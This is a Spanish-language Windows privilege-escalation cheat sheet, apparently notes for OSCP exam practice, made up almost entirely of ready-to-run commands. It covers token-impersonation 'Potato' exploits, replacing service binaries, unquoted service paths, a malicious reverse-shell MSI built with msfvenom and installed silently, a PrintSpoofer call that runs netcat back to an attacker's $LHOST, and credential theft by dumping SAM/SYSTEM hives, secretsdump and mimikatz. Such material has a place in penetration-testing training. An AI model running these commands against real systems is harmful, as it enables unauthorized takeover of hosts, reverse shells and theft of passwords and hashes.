# Comandos — Escalada de privilegios en Windows

> Orden: `whoami /priv` y `whoami /groups` → servicios → rutas/registro → AlwaysInstallElevated → tokens (SeImpersonate) → credenciales guardadas → kernel. Consulta **LOLBAS**: <https://lolbas-project.github.io>

## Enumeración automática

```powershell
# winPEAS
.\winPEASany.exe > loot\winpeas.txt
# PowerUp
powershell -ep bypass
. .\PowerUp.ps1 ; Invoke-AllChecks
# PrivescCheck
powershell -ep bypass -c ". .\PrivescCheck.ps1; Invoke-PrivescCheck -Extended"
```

## Enumeración manual

```cmd
whoami /priv
whoami /groups
whoami /all
systeminfo
hostname & ipconfig /all
net user & net user <user> & net localgroup administrators
wmic qfe get HotFixID,InstalledOn          :: parches
netstat -ano                                :: puertos (localhost)
tasklist /svc
```

---

## 1) Privilegios de token (lo más común en OSCP)

```cmd
whoami /priv
```
- **SeImpersonatePrivilege / SeAssignPrimaryToken** (servicios, IIS, MSSQL) → *Potato*:

```cmd
:: Elige según versión de Windows
PrintSpoofer.exe -i -c cmd
GodPotato -cmd "cmd /c whoami"
JuicyPotatoNG.exe -t * -p cmd.exe -a "/c whoami"
:: con reverse shell
PrintSpoofer.exe -c "c:\temp\nc.exe $LHOST $LPORT -e cmd"
```
- **SeBackupPrivilege** → copiar SAM/SYSTEM y volcar hashes.
- **SeRestore / SeTakeOwnership** → tomar control de binarios de servicio.

## 2) Servicios mal configurados

```cmd
:: Servicios y permisos
sc query
accesschk.exe /accepteula -uwcqv <user> *          :: servicios modificables
:: Binario del servicio escribible → reemplázalo
sc qc <servicio>
sc config <servicio> binPath= "C:\temp\rev.exe"
sc stop <servicio> & sc start <servicio>
:: unquoted service path (ruta con espacios sin comillas)
wmic service get name,pathname,startmode | findstr /i /v "C:\Windows" | findstr /i /v """
:: coloca C:\Program.exe o C:\Program Files\sub\...
:: permisos sobre el registro del servicio
```

## 3) AlwaysInstallElevated

```cmd
reg query HKLM\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
reg query HKCU\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
:: ambos =1 → MSI malicioso
msfvenom -p windows/x64/shell_reverse_tcp LHOST=$LHOST LPORT=$LPORT -f msi -o rev.msi
msiexec /quiet /qn /i C:\temp\rev.msi
```

## 4) Credenciales guardadas

```cmd
:: Ficheros de desatendido
type C:\Windows\Panther\Unattend.xml
type C:\Windows\System32\sysprep\sysprep.xml
:: Autologon en registro
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon"
:: Credenciales guardadas
cmdkey /list
runas /savecred /user:admin cmd
:: Buscar en disco
findstr /si password *.txt *.xml *.config *.ini
:: PowerShell history
type %USERPROFILE%\AppData\Roaming\Microsoft\Windows\PowerShell\PSReadline\ConsoleHost_history.txt
```

## 5) Volcado de hashes / secrets

```cmd
:: Copia de SAM/SYSTEM (con SeBackup o shadow copy)
reg save HKLM\SAM sam.save & reg save HKLM\SYSTEM system.save
```
```bash
# En Kali
impacket-secretsdump -sam sam.save -system system.save LOCAL
# o mimikatz en la víctima:
#   privilege::debug ; sekurlsa::logonpasswords ; lsadump::sam
```

## 6) Kernel / parches

```cmd
systeminfo
```
```bash
# En Kali
# Windows-Exploit-Suggester / wesng con el systeminfo
python wes.py systeminfo.txt
searchsploit <KBxxxx / version>
```

## Scheduled tasks

```cmd
schtasks /query /fo LIST /v | findstr /i "taskname run author"
:: tarea que ejecuta un script escribible → inyecta tu comando
```

> Al ser SYSTEM/Administrator → captura `proof.txt` con `type` **y** `ipconfig` en pantalla ([capturas](../Informe/Capturas-obligatorias.md)).
